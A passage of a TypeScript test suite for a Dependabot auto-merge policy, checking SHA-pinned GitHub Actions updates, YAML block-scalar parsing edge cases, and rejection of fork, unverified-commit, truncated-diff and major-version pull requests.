      '        args:',
      '          - |2',
      `            uses: actions/checkout@${SHA_1} # v7.0.1`,
    ].join('\n');
    const head = base.replace(`${SHA_1} # v7.0.1`, `${SHA_2} # v7.0.2`);
    expect(
      evaluateGithubActionsDiff({
        files: makeWorkflowFiles('.github/workflows/ci.yml', base, head),
        resolvedTagShas: { 'actions/checkout@v7.0.2': SHA_2 },
      }),
    ).toMatchObject({ ok: false, code: 'UNALLOWED_WORKFLOW_EDIT' });
  });

  it('handles block-scalar boundary indents, blank/nested lines, uses spacing/anchors, mixed major updates, and malformed collector inputs', () => {
    // Exiting block scalar at exact same indent (baseIndent === blockScalarIndent) allows the sibling uses: line
    const baseSameIndentAfterScalar = [
      'jobs:',
      '  check:',
      '    steps:',
      '      - name: |',
      '          multiline title',
      `        uses: actions/checkout@${SHA_1} # v7.0.1`,
      '# run: |',
      `      -   uses:   actions/setup-node@${SHA_3}   #   v4.0.0   `,
    ].join('\n');
    const headSameIndentAfterScalar = [
      'jobs:',
      '  check:',
      '    steps:',
      '      - name: |',
      '          multiline title',
      `        uses: actions/checkout@${SHA_2} # v7.0.2`,
      '# run: |',
      `      -   uses:   actions/setup-node@${SHA_4}   #   v4.1.0   `,
    ].join('\n');
    const okBoundary = evaluateGithubActionsDiff({
      files: makeWorkflowFiles(
        '.github/workflows/ci.yml',
        baseSameIndentAfterScalar,
        headSameIndentAfterScalar,
      ),
      resolvedTagShas: {
        'actions/checkout@v7.0.2': SHA_2,
        'actions/setup-node@v4.1.0': SHA_4,
      },
    });
    expect(okBoundary).toEqual({
      ok: true,
      code: 'OK',
      message: 'GitHub Actions 更新の検証が完了しました',
      updates: [
        {
          path: '.github/workflows/ci.yml',
          repo: 'actions/checkout',
          subpath: '',
          prevSha: SHA_1,
          nextSha: SHA_2,
          prevTag: 'v7.0.1',
          nextTag: 'v7.0.2',
          updateType: 'patch',
        },
        {
          path: '.github/workflows/ci.yml',
          repo: 'actions/setup-node',
          subpath: '',
          prevSha: SHA_3,
          nextSha: SHA_4,
          prevTag: 'v4.0.0',
          nextTag: 'v4.1.0',
          updateType: 'minor',
        },
      ],
      hasMajorUpdate: false,
    });

    // Whitespace-only line (indent < blockScalarIndent) and nested key: | inside block scalar must NOT exit block scalar
    for (const header of [
      '      - run: |',
      '      - run: >',
      '      - run: |-',
      '      - run: |+ # inline comment',
      '        run:|',
    ]) {
      const baseNested = [
        'jobs:',
        '  check:',
        '    steps:',
        header,
        '          echo "start"',
        '  ',
        '          nested: |',
        `         uses: actions/checkout@${SHA_1} # v7.0.1`,
      ].join('\n');
      const headNested = baseNested.replace(
        `         uses: actions/checkout@${SHA_1} # v7.0.1`,
        `         uses: actions/checkout@${SHA_2} # v7.0.2`,
      );
      const blocked = evaluateGithubActionsDiff({
        files: makeWorkflowFiles(
          '.github/workflows/ci.yml',
          baseNested,
          headNested,
        ),
        resolvedTagShas: { 'actions/checkout@v7.0.2': SHA_2 },
      });
      expect(blocked.ok, header).toBe(false);
      expect(blocked.code, header).toBe('UNALLOWED_WORKFLOW_EDIT');
      expect(blocked.message, header).toContain(':8 ');
    }

    // Anchor and malformed uses edits (leading/trailing tokens, uses <-> non-uses)
    for (const [bLine, hLine] of [
      [
        `foo - uses: actions/checkout@${SHA_1} # v7.0.1`,
        `foo - uses: actions/checkout@${SHA_2} # v7.0.2`,
      ],
      [
        `      - uses: actions/checkout@${SHA_1} # v7.0.1`,
        `      - uses: actions/checkout@${SHA_2} # v7.0.2 extra`,
      ],
      [
        `      - uses: actions/checkout@${SHA_1} # v7.0.1`,
        '      - run: echo replaced',
      ],
      [
        '      - run: echo replaced',
        `      - uses: actions/checkout@${SHA_2} # v7.0.2`,
      ],
    ]) {
      const res = evaluateGithubActionsDiff({
        files: makeWorkflowFiles('.github/workflows/ci.yml', bLine, hLine),
        resolvedTagShas: { 'actions/checkout@v7.0.2': SHA_2 },
      });
      expect(res.ok).toBe(false);
      expect(res.code).toBe('UNALLOWED_WORKFLOW_EDIT');
    }

    // Workflow path anchors, non-object/non-string path, missing headContent, null resolvedTagShas
    for (const badFile of [
      null as unknown as WorkflowFileDiff,
      { path: 123 as unknown as string, baseContent: 'a', headContent: 'b' },
      {
        path: 'prefix/.github/workflows/ci.yml',
        baseContent: 'a',
        headContent: 'b',
      },
      {
        path: '.github/workflows/ci.yml.bak',
        baseContent: 'a',
        headContent: 'b',
      },
    ]) {
      expect(
        evaluateGithubActionsDiff({ files: [badFile], resolvedTagShas: {} })
          .code,
      ).toBe('INVALID_WORKFLOW_PATH');
    }

    expect(
      evaluateGithubActionsDiff({
        files: [
          {
            path: '.github/workflows/ci.yml',
            baseContent: `      - uses: actions/checkout@${SHA_1} # v7.0.1`,
            headContent: null,
          },
        ],
        resolvedTagShas: { 'actions/checkout@v7.0.2': SHA_2 },
      }).code,
    ).toBe('WORKFLOW_CONTENT_MISSING');

    expect(
      evaluateGithubActionsDiff({
        files: makeWorkflowFiles(
          '.github/workflows/ci.yml',
          `      - uses: actions/checkout@${SHA_1} # v7.0.1`,
          `      - uses: actions/checkout@${SHA_2} # v7.0.2`,
        ),
        resolvedTagShas: null,
      }).code,
    ).toBe('ACTION_TAG_SHA_MISMATCH');

    // Mixed patch + major workflow updates still fail with MAJOR_ACTION_UPDATE
    const mixedMajorAction = evaluateGithubActionsDiff({
      files: makeWorkflowFiles(
        '.github/workflows/ci.yml',
        [
          `      - uses: actions/checkout@${SHA_1} # v7.0.1`,
          `      - uses: actions/setup-node@${SHA_3} # v4.0.0`,
        ].join('\n'),
        [
          `      - uses: actions/checkout@${SHA_2} # v7.0.2`,
          `      - uses: actions/setup-node@${SHA_4} # v5.0.0`,
        ].join('\n'),
      ),
      resolvedTagShas: {
        'actions/checkout@v7.0.2': SHA_2,
        'actions/setup-node@v5.0.0': SHA_4,
      },
    });
    expect(mixedMajorAction.ok).toBe(false);
    expect(mixedMajorAction.code).toBe('MAJOR_ACTION_UPDATE');
    expect(mixedMajorAction.hasMajorUpdate).toBe(true);
    expect(mixedMajorAction.updates).toHaveLength(2);

    // collectUpdatedActionTagRefs skips line-count-changed files, unchanged lines, repo swaps, non-uses lines, and malformed entries
    expect(
      collectUpdatedActionTagRefs([
        null as unknown as WorkflowFileDiff,
        { path: 123 as unknown as string, baseContent: 'a', headContent: 'b' },
        {
          path: '.github/workflows/ci.yml',
          baseContent: null,
          headContent: 'b',
        },
        {
          path: '.github/workflows/ci.yml',
          baseContent: 'a',
          headContent: null,
        },
        {
          path: '.github/workflows/line-diff.yml',
          baseContent: `      - uses: actions/checkout@${SHA_1} # v7.0.1`,
          headContent: `      - uses: actions/checkout@${SHA_2} # v7.0.2\n      - run: echo x`,
        },
        {
          path: '.github/workflows/misc.yml',
          baseContent: [
            `      - uses: actions/checkout@${SHA_1} # v7.0.1`,
            `      - uses: actions/checkout@${SHA_1} # v7.0.1`,
            'permissions: read',
            `      - uses: actions/setup-node@${SHA_3} # v4.0.0`,
          ].join('\n'),
          headContent: [
            `      - uses: actions/checkout@${SHA_1} # v7.0.1`,
            `      - uses: actions/setup-node@${SHA_2} # v7.0.2`,
            'permissions: write',
            `      - uses: actions/setup-node@${SHA_4} # v4.1.0`,
          ].join('\n'),
        },
      ]),
    ).toEqual([{ repo: 'actions/setup-node', tag: 'v4.1.0' }]);
  });
});

describe('evaluateDependabotPolicy security gates', () => {
  it('blocks when paused is true', () => {
    const fixture = makeAstroPatchFixture();
    const result = evaluateDependabotPolicy({
      pr: makePr(),
      commits: [makeCommit()],
      changedFiles: ['package.json', 'pnpm-lock.yaml'],
      repoFullName: REPO,
      ecosystemData: fixture,
      paused: true,
    });
    expect(result.eligible).toBe(false);
    expect(result.reasonCode).toBe('DEPENDABOT_AUTO_MERGE_PAUSED');
    expect(result.requiresManualReview).toBe(true);
  });

  it('rejects invalid PR metadata (state, draft, baseRef, fork, author)', () => {
    const fixture = makeAstroPatchFixture();
    const cases: Array<[Partial<DependabotPrMeta>, string]> = [
      [{ state: 'closed' }, 'PR_NOT_OPEN'],
      [{ draft: true }, 'PR_IS_DRAFT'],
      [{ baseRef: 'release' }, 'PR_BASE_NOT_MAIN'],
      [{ headRepoFullName: 'attacker/e2e-zero-to-hero' }, 'PR_FROM_FORK'],
      [
        { user: { login: 'rymetry', type: 'User' } },
        'PR_AUTHOR_NOT_DEPENDABOT',
      ],
      [
        { user: { login: DEPENDABOT_LOGIN, type: 'User' } },
        'PR_AUTHOR_NOT_DEPENDABOT',
      ],
      [{ user: null }, 'PR_AUTHOR_NOT_DEPENDABOT'],
    ];

    for (const [override, expectedCode] of cases) {
      const result = evaluateDependabotPolicy({
        pr: makePr(override),
        commits: [makeCommit()],
        changedFiles: ['package.json', 'pnpm-lock.yaml'],
        repoFullName: REPO,
        ecosystemData: fixture,
      });
      expect(result.eligible).toBe(false);
      expect(result.reasonCode).toBe(expectedCode);
    }

    expect(
      evaluateDependabotPolicy({
        pr: null,
        commits: [makeCommit()],
        changedFiles: ['package.json'],
        repoFullName: REPO,
        ecosystemData: fixture,
      }).reasonCode,
    ).toBe('INVALID_PR_META');
  });

  it('supports allowMerged mode for merged PRs while keeping all other policy checks enforced', () => {
    const fixture = makeAstroPatchFixture();

    const defaultClosedMerged = evaluateDependabotPolicy({
      pr: makePr({ state: 'closed', merged: true }),
      commits: [makeCommit()],
      changedFiles: ['package.json', 'pnpm-lock.yaml'],
      repoFullName: REPO,
      ecosystemData: fixture,
    });
    expect(defaultClosedMerged.eligible).toBe(false);
    expect(defaultClosedMerged.reasonCode).toBe('PR_NOT_OPEN');

    const explicitFalseClosedMerged = evaluateDependabotPolicy({
      pr: makePr({ state: 'closed', merged: true }),
      commits: [makeCommit()],
      changedFiles: ['package.json', 'pnpm-lock.yaml'],
      repoFullName: REPO,
      ecosystemData: fixture,
      allowMerged: false,
    });
    expect(explicitFalseClosedMerged.eligible).toBe(false);
    expect(explicitFalseClosedMerged.reasonCode).toBe('PR_NOT_OPEN');

    const mergedNpm = evaluateDependabotPolicy({
      pr: makePr({ state: 'closed', merged: true }),
      commits: [makeCommit()],
      changedFiles: ['package.json', 'pnpm-lock.yaml'],
      repoFullName: REPO,
      ecosystemData: fixture,
      allowMerged: true,
    });
    expect(mergedNpm.eligible).toBe(true);
    expect(mergedNpm.reasonCode).toBe('ELIGIBLE_NPM');
    expect(mergedNpm.requiresManualReview).toBe(false);

    const mergedActions = evaluateDependabotPolicy({
      pr: makePr({ state: 'closed', merged: true }),
      commits: [makeCommit()],
      changedFiles: ['.github/workflows/ci.yml'],
      repoFullName: REPO,
      ecosystemData: {
        workflowFiles: [
          {
            path: '.github/workflows/ci.yml',
            baseContent: `      - uses: actions/checkout@${SHA_1} # v7.0.1`,
            headContent: `      - uses: actions/checkout@${SHA_2} # v7.0.2`,
          },
        ],
      },
      resolvedTagShas: { 'actions/checkout@v7.0.2': SHA_2 },
      allowMerged: true,
    });
    expect(mergedActions.eligible).toBe(true);
    expect(mergedActions.reasonCode).toBe('ELIGIBLE_GITHUB_ACTIONS');
    expect(mergedActions.requiresManualReview).toBe(false);

    for (const prOverride of [
      { state: 'closed', merged: false },
      { state: 'closed' },
      { state: 'open', merged: false },
      { state: 'open', merged: true },
    ] satisfies Array<Partial<DependabotPrMeta>>) {
      const notMerged = evaluateDependabotPolicy({
        pr: makePr(prOverride),
        commits: [makeCommit()],
        changedFiles: ['package.json', 'pnpm-lock.yaml'],
        repoFullName: REPO,
        ecosystemData: fixture,
        allowMerged: true,
      });
      expect(notMerged.eligible).toBe(false);
      expect(notMerged.reasonCode).toBe('PR_NOT_MERGED');
    }

    const enforcedChecks: Array<
      [Parameters<typeof evaluateDependabotPolicy>[0], string]
    > = [
      [
        {
          pr: makePr({ state: 'closed', merged: true, draft: true }),
          commits: [makeCommit()],
          changedFiles: ['package.json', 'pnpm-lock.yaml'],
          repoFullName: REPO,
          ecosystemData: fixture,
          allowMerged: true,
        },
        'PR_IS_DRAFT',
      ],
      [
        {
          pr: makePr({ state: 'closed', merged: true, baseRef: 'release' }),
          commits: [makeCommit()],
          changedFiles: ['package.json', 'pnpm-lock.yaml'],
          repoFullName: REPO,
          ecosystemData: fixture,
          allowMerged: true,
        },
        'PR_BASE_NOT_MAIN',
      ],
      [
        {
          pr: makePr({
            state: 'closed',
            merged: true,
            headRepoFullName: 'attacker/e2e-zero-to-hero',
          }),
          commits: [makeCommit()],
          changedFiles: ['package.json', 'pnpm-lock.yaml'],
          repoFullName: REPO,
          ecosystemData: fixture,
          allowMerged: true,
        },
        'PR_FROM_FORK',
      ],
      [
        {
          pr: makePr({
            state: 'closed',
            merged: true,
            user: { login: 'rymetry', type: 'User' },
          }),
          commits: [makeCommit()],
          changedFiles: ['package.json', 'pnpm-lock.yaml'],
          repoFullName: REPO,
          ecosystemData: fixture,
          allowMerged: true,
        },
        'PR_AUTHOR_NOT_DEPENDABOT',
      ],
      [
        {
          pr: makePr({ state: 'closed', merged: true }),
          commits: [makeCommit({ verified: false })],
          changedFiles: ['package.json', 'pnpm-lock.yaml'],
          repoFullName: REPO,
          ecosystemData: fixture,
          allowMerged: true,
        },
        'UNVERIFIED_OR_FOREIGN_COMMIT',
      ],
      [
        {
          pr: makePr({ state: 'closed', merged: true }),
          commits: [makeCommit()],
          changedFiles: ['package.json', 'pnpm-lock.yaml'],
          diffTruncated: true,
          repoFullName: REPO,
          ecosystemData: fixture,
          allowMerged: true,
        },
        'DIFF_TRUNCATED',
      ],
      [
        {
          pr: makePr({ state: 'closed', merged: true }),
          commits: [makeCommit()],
          changedFiles: ['.github/wrangler/package.json'],
          repoFullName: REPO,
          ecosystemData: fixture,
          allowMerged: true,
        },
        'DEPLOY_WRANGLER_DIR_CHANGED',
      ],
      [
        {
          pr: makePr({ state: 'closed', merged: true }),
          commits: [makeCommit()],
          changedFiles: ['package.json', 'pnpm-lock.yaml'],
          repoFullName: REPO,
          ecosystemData: fixture,
          manualOverrides: ['astro'],
          allowMerged: true,
        },
        'MANUAL_REVIEW_PACKAGE',
      ],
      [
        {
          pr: makePr({ state: 'closed', merged: true }),
          commits: [makeCommit()],
          changedFiles: ['package.json', 'pnpm-lock.yaml'],
          repoFullName: REPO,
          ecosystemData: fixture,
          paused: true,
          allowMerged: true,
        },
        'DEPENDABOT_AUTO_MERGE_PAUSED',
      ],
    ];

    for (const [input, expectedCode] of enforcedChecks) {
      const result = evaluateDependabotPolicy(input);
      expect(result.eligible).toBe(false);
      expect(result.reasonCode).toBe(expectedCode);
    }
  });

  it('enforces commit count boundaries (1..250) and verified web-flow Bot authorship', () => {
    const fixture = makeAstroPatchFixture();

    const exact250 = evaluateDependabotPolicy({
      pr: makePr({ commitsCount: 250 }),
      commits: Array.from({ length: 250 }, (_, i) =>
        makeCommit({
          sha: i === 249 ? SHA_1 : i.toString(16).padStart(40, '0'),
        }),
      ),
      changedFiles: ['package.json', 'pnpm-lock.yaml'],
      repoFullName: REPO,
      ecosystemData: fixture,
    });
    expect(exact250.eligible).toBe(true);

    const over250 = evaluateDependabotPolicy({
      pr: makePr({ commitsCount: 251 }),
      commits: Array.from({ length: 251 }, () => makeCommit()),
      changedFiles: ['package.json', 'pnpm-lock.yaml'],
      repoFullName: REPO,
      ecosystemData: fixture,
    });
    expect(over250.eligible).toBe(false);
    expect(over250.reasonCode).toBe('COMMIT_COUNT_MISMATCH');

    const zeroCommits = evaluateDependabotPolicy({
      pr: makePr({ commitsCount: 0 }),
      commits: [],
      changedFiles: ['package.json', 'pnpm-lock.yaml'],
      repoFullName: REPO,
      ecosystemData: fixture,
    });
    expect(zeroCommits.reasonCode).toBe('COMMIT_COUNT_MISMATCH');

    const countMismatch = evaluateDependabotPolicy({
      pr: makePr({ commitsCount: 2 }),
      commits: [makeCommit()],
      changedFiles: ['package.json', 'pnpm-lock.yaml'],
      repoFullName: REPO,
      ecosystemData: fixture,
    });
    expect(countMismatch.reasonCode).toBe('COMMIT_COUNT_MISMATCH');

    const badCommits: Array<Partial<DependabotPrCommit>> = [
      { verified: false },
      { verificationReason: 'unsigned' },
      { committerLogin: 'dependabot[bot]' },
      { authorLogin: 'rymetry' },
      { authorType: 'User' },
    ];
    for (const bad of badCommits) {
      const res = evaluateDependabotPolicy({
        pr: makePr({ commitsCount: 2 }),
        commits: [makeCommit(), makeCommit(bad)],
        changedFiles: ['package.json', 'pnpm-lock.yaml'],
        repoFullName: REPO,
        ecosystemData: fixture,
      });
      expect(res.eligible).toBe(false);
      expect(res.reasonCode).toBe('UNVERIFIED_OR_FOREIGN_COMMIT');
      expect(res.message).not.toContain('@dependabot rebase');
    }
  });

  it('rejects truncated diffs, empty files, mixed ecosystems, other files, and incomplete workflow diffs', () => {
    const fixture = makeAstroPatchFixture();

    expect(
      evaluateDependabotPolicy({
        pr: makePr(),
        commits: [makeCommit()],
        changedFiles: ['package.json', 'pnpm-lock.yaml'],
        diffTruncated: true,
        repoFullName: REPO,
        ecosystemData: fixture,
      }).reasonCode,
    ).toBe('DIFF_TRUNCATED');

    expect(
      evaluateDependabotPolicy({
        pr: makePr(),
        commits: [makeCommit()],
        changedFiles: [],
        repoFullName: REPO,
        ecosystemData: fixture,
      }).reasonCode,
    ).toBe('NO_CHANGED_FILES');

    expect(
      evaluateDependabotPolicy({
        pr: makePr(),
        commits: [makeCommit()],
        changedFiles: ['package.json', '.github/workflows/ci.yml'],
        repoFullName: REPO,
        ecosystemData: fixture,
      }).reasonCode,
    ).toBe('UNSUPPORTED_CHANGED_FILES');

    expect(
      evaluateDependabotPolicy({
        pr: makePr(),
        commits: [makeCommit()],
        changedFiles: ['.agents/skills/e2e/SKILL.md'],
        repoFullName: REPO,
        ecosystemData: null,
      }).reasonCode,
    ).toBe('UNSUPPORTED_CHANGED_FILES');

    expect(
      evaluateDependabotPolicy({
        pr: makePr(),
        commits: [makeCommit()],
        changedFiles: ['package.json', 'pnpm-lock.yaml'],
        repoFullName: REPO,
        ecosystemData: null,
      }).reasonCode,
    ).toBe('MISSING_ECOSYSTEM_DATA');

    expect(
      evaluateDependabotPolicy({
        pr: makePr(),
        commits: [makeCommit()],
        changedFiles: ['.github/workflows/ci.yml'],
        repoFullName: REPO,
        ecosystemData: null,
      }).reasonCode,
    ).toBe('MISSING_ECOSYSTEM_DATA');

    expect(
      evaluateDependabotPolicy({
        pr: makePr(),
        commits: [makeCommit()],
        changedFiles: [
          '.github/workflows/ci.yml',
          '.github/workflows/release-watch.yml',
        ],
        repoFullName: REPO,
        ecosystemData: {
          workflowFiles: [
            {
              path: '.github/workflows/ci.yml',
              baseContent: `      - uses: actions/checkout@${SHA_1} # v7.0.1`,
              headContent: `      - uses: actions/checkout@${SHA_2} # v7.0.2`,
            },
          ],
        },
        resolvedTagShas: { 'actions/checkout@v7.0.2': SHA_2 },
      }),
    ).toMatchObject({
      eligible: false,
      reasonCode: 'WORKFLOW_DIFF_INCOMPLETE',
      ecosystem: 'github-actions',
    });

    // Same-length workflowFiles with a mismatched path & null entry
    expect(
      evaluateDependabotPolicy({
        pr: makePr(),
        commits: [makeCommit()],
        changedFiles: [
          '.github/workflows/ci.yml',
          '.github/workflows/release-watch.yml',
        ],
        repoFullName: REPO,
        ecosystemData: {
          workflowFiles: [
            {
              path: '.github/workflows/ci.yml',
              baseContent: `      - uses: actions/checkout@${SHA_1} # v7.0.1`,
              headContent: `      - uses: actions/checkout@${SHA_2} # v7.0.2`,
            },
            null as unknown as WorkflowFileDiff,
          ],
        },
        resolvedTagShas: { 'actions/checkout@v7.0.2': SHA_2 },
      }),
    ).toMatchObject({
      eligible: false,
      reasonCode: 'WORKFLOW_DIFF_INCOMPLETE',
      ecosystem: 'github-actions',
    });

    // Individual gate guards: empty/non-string repoFullName, wrong Bot login, non-array commits / non-integer commitsCount, invalid changedFiles entries, non-array workflowFiles
    expect(
      evaluateDependabotPolicy({
        pr: makePr({ headRepoFullName: '' }),
        commits: [makeCommit()],
        changedFiles: ['package.json'],
        repoFullName: '',
        ecosystemData: fixture,
      }).reasonCode,
    ).toBe('PR_FROM_FORK');

    expect(
      evaluateDependabotPolicy({
        pr: makePr({ headRepoFullName: null as unknown as string }),
        commits: [makeCommit()],
        changedFiles: ['package.json'],
        repoFullName: null as unknown as string,
        ecosystemData: fixture,
      }).reasonCode,
    ).toBe('PR_FROM_FORK');

    expect(
      evaluateDependabotPolicy({
        pr: makePr({ user: { login: 'other-bot[bot]', type: 'Bot' } }),
        commits: [makeCommit()],
        changedFiles: ['package.json'],
        repoFullName: REPO,
        ecosystemData: fixture,
      }).reasonCode,
    ).toBe('PR_AUTHOR_NOT_DEPENDABOT');

    expect(
      evaluateDependabotPolicy({
        pr: makePr({ commitsCount: 1 }),
        commits: null,
        changedFiles: ['package.json'],
        repoFullName: REPO,
        ecosystemData: fixture,
      }).reasonCode,
    ).toBe('COMMIT_COUNT_MISMATCH');

    expect(
      evaluateDependabotPolicy({
        pr: makePr({ commitsCount: 1.5 }),
        commits: [makeCommit()],
        changedFiles: ['package.json'],
        repoFullName: REPO,
        ecosystemData: fixture,
      }).reasonCode,
    ).toBe('COMMIT_COUNT_MISMATCH');

    for (const badChangedFiles of [
      ['package.json', ''],
      ['package.json', 123 as unknown as string],
    ]) {
      expect(
        evaluateDependabotPolicy({
          pr: makePr(),
          commits: [makeCommit()],
          changedFiles: badChangedFiles,
          repoFullName: REPO,
          ecosystemData: fixture,
        }).reasonCode,
      ).toBe('NO_CHANGED_FILES');
    }

    expect(
      evaluateDependabotPolicy({
        pr: makePr(),
        commits: [makeCommit()],
        changedFiles: ['.github/workflows/ci.yml'],
        repoFullName: REPO,
        ecosystemData: {
          workflowFiles: 'not-an-array' as unknown as WorkflowFileDiff[],
        },
      }),
    ).toMatchObject({
      eligible: false,
      reasonCode: 'MISSING_ECOSYSTEM_DATA',
      ecosystem: 'github-actions',
    });

    expect(
      evaluateDependabotPolicy({
        pr: makePr(),
        commits: [makeCommit()],
        changedFiles: ['package.json', 'pnpm-lock.yaml'],
        repoFullName: REPO,
        ecosystemData: { ...fixture, headPackageJson: null },
      }),
    ).toMatchObject({
      eligible: false,
      reasonCode: 'INVALID_PACKAGE_JSON',
      ecosystem: 'npm',
      updatedPackages: [],
      syncedPackages: [],
    });
  });

  it('does not treat an indented YAML comment ending with block scalar syntax as starting a block scalar', () => {
    const baseContent = [
      'jobs:',
      '  check:',
      '    steps:',
      '      # run: |',
      `      - uses: actions/checkout@${SHA_1} # v7.0.1`,
    ].join('\n');
    const headContent = [
      'jobs:',
      '  check:',
      '    steps:',
      '      # run: |',
      `      - uses: actions/checkout@${SHA_2} # v7.0.2`,
    ].join('\n');

    const res = evaluateGithubActionsDiff({
      files: [{ path: '.github/workflows/ci.yml', baseContent, headContent }],
      resolvedTagShas: { 'actions/checkout@v7.0.2': SHA_2 },
    });
    expect(res.ok).toBe(true);
    expect(res.code).toBe('OK');
    expect(res.updates).toHaveLength(1);
    expect(res.updates[0].nextSha).toBe(SHA_2);
  });
});
